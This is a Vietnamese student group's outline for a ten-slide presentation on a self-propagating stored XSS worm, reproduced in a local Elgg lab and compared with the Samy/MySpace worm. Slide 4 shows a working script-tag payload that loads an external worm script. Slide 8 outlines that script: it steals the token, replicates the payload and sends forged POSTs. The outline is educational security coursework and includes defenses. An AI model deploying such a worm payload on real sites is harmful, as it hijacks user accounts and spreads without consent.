# Dàn ý 10 slide — bản LaTeX (trình bày ~10 phút)

> **Đề tài:** Self-Propagation XSS Worm qua trường *Brief Description* (giới hạn 250 ký tự).  
> **Nhóm 3:** Nguyễn Đức Quang (23001927) · Nguyễn Văn Tài (23001927) · Hà Minh Quang (23001916).  
> **File slide:** [`deliverables/slides_xss_worm.tex`](../deliverables/slides_xss_worm.tex) — Beamer, tông xanh blue.  
> **Kịch bản nói:** [`docs/slide_presentation_script.md`](slide_presentation_script.md) — bản 10 phút.  
> **Hướng dẫn demo:** [`docs/lab_report.md`](lab_report.md).

> **Phạm vi:** demo chạy trên lab cục bộ `127.0.0.1`, tài khoản giả lập; không tấn công hệ thống thật.
> Phần đối chiếu Samy/MySpace chỉ để chứng minh cơ chế, không phải hướng dẫn tấn công.

---

## Slide 1 — Mở đầu (0:00–0:35) · Quang
- Tiêu đề, 3 thành viên + MSV, hộp phạm vi an toàn.
- Thông điệp: lab cục bộ, tài khoản giả, không tấn công thật.
- Hình: không cần; dùng nền xanh và hộp cam kết.

## Slide 2 — Stored XSS 4 bước (0:35–1:25) · Tài
- Sơ đồ: Nhập → Lưu → Render không encode → Trình duyệt thực thi.
- Nhãn: OWASP A03:2021 · CWE-79.
- Điểm chí tử: thiếu output encoding.
- Hình: sơ đồ TikZ trong file `.tex`.

## Slide 3 — Từ XSS đến worm & Samy/MySpace (1:25–2:30) · Minh Quang
- So sánh XSS thường vs XSS Worm.
- Worm = XSS (CWE-79) + CSRF (CWE-352).
- Sự kiện Samy Kamkar, MySpace 2005: hơn 1 triệu hồ sơ trong chưa đầy 24 giờ.
- 3 hành vi worm trong lab: kết bạn, đổi About me, ghi lại payload.
- Hình: bảng + hộp sự kiện.

## Slide 4 — Bài toán 250 ký tự & payload link-based (2:30–3:25) · Tài
- Self-contained worm > 1000 ký tự → không vừa 250.
- Payload: `<script src=http://127.0.0.1:8000/x.js></script>` — **48/250**.
- 3 mẹo rút gọn: bỏ nháy, tên file ngắn, IP/cổng ngắn.
- Hình: code + bảng đếm ký tự.

## Slide 5 — Kiến trúc & vì sao script ngoài chạy được (3:25–4:10) · Tài
- Sơ đồ 3 thành phần: trình duyệt nạn nhân ↔ app Elgg lab ↔ web server attacker.
- Script cross-origin nhưng chạy same-origin → đọc token, gửi cookie.
- Ba tầng giới hạn: độ dài trường, kích thước file ngoài, chính sách thực thi.
- Hình: sơ đồ TikZ.

## Slide 6 — Kịch bản demo 5 bước (4:10–5:00) · Quang
- Chạy `python3 lab/run_lab.py`.
- Samy dán payload; Alice mở profile Samy; worm chạy; Boby mở profile Alice.
- DevTools cần thấy `GET /x.js` + 2 POST.
- Hình: bảng 5 bước.

## Slide 7 — Kết quả demo (5:00–6:10) · Quang
- Ảnh hồ sơ Alice bị hack (lab localhost).
- Ảnh đối chiếu từ môi trường SEED.
- Bằng chứng: About me đúng MSV, Brief chứa payload, Network 3 request, 27/27 PASS.
- Hình: `deliverables/assets/alice_local.png`, `alice_real.jpeg`.

## Slide 8 — Giải thích mã `x.js` (6:10–7:05) · Tài
- 4 khối: đọc token → tái tạo payload → gửi 2 POST → redirect.
- Nhấn mạnh `credentials: "same-origin"` và `currentScript.src`.
- Vì sao HttpOnly không đủ.
- Hình: code listing + bảng khối.

## Slide 9 — Đối chiếu thực tế & phòng chống (7:05–8:20) · Minh Quang
- Bảng lab ↔ Samy/Elgg: cùng sink, cùng cơ chế trình duyệt, cùng mẫu tấn công.
- Kết luận: không phải "may mắn của môi trường giả lập".
- 4 lớp phòng chống: output encoding, sanitization, CSP, anti-CSRF + SameSite.
- Lưu ý: HttpOnly không đủ.

## Slide 10 — Tổng kết, phân công, khai báo AI (8:20–9:40) · Minh Quang → Quang
- Kết luận: tái hiện thành công trong lab; giới hạn độ dài không phải bảo mật.
- Phân công 3 thành viên.
- Khai báo AI mức 2 — đồng sáng tạo.
- Lời cảm ơn.

---

## Ghi chú biên dịch

```bash
cd deliverables
bash build_slides.sh
# hoặc: xelatex slides_xss_worm.tex && xelatex slides_xss_worm.tex
```

Yêu cầu: TeX Live có `beamer`, `tikz`, `listings`, `fontspec`, `booktabs`, `tabularx`.
Dùng **XeLaTeX** hoặc **LuaLaTeX** để hiển thị tiếng Việt đúng.
